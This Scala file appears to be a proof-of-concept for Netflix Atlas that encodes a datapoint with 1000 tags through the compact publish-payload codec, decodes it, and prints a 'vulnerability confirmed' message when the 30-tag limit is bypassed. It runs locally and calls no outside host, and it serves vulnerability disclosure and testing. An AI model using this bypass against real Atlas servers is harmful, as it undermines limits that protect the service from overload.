package com.netflix.atlas.webapi

import com.netflix.atlas.core.util.SortedTagMap

object PublishPayloadsLimitDemonstration {
  def main(args: Array[String]): Unit = {
    val numTags = 1000 // More than max-permitted-tags (30)
    val tagsList = (0 until numTags).flatMap(i => Seq(s"key$i", s"value$i")).toList
    val tagsArray = tagsList.toArray

    // ItemId must be 40 hex characters
    val id = "0" * 40

    val payload = PublishPayloads.encodeCompactBatch(
        List(com.netflix.atlas.core.model.DatapointTuple(
            com.netflix.atlas.core.model.ItemId(id),
            SortedTagMap(tagsArray),
            123456789L,
            1.0
        ))
    )

    val datapoints = PublishPayloads.decodeCompactBatch(payload)
    val actualTags = datapoints.head.tags.size
    println(s"Encoded payload with $numTags tags.")
    println(s"Decoded $actualTags tags.")

    if (actualTags > 30) {
      println("VULNERABILITY CONFIRMED: Bypassed max-permitted-tags limit (30)")
    }
  }
}
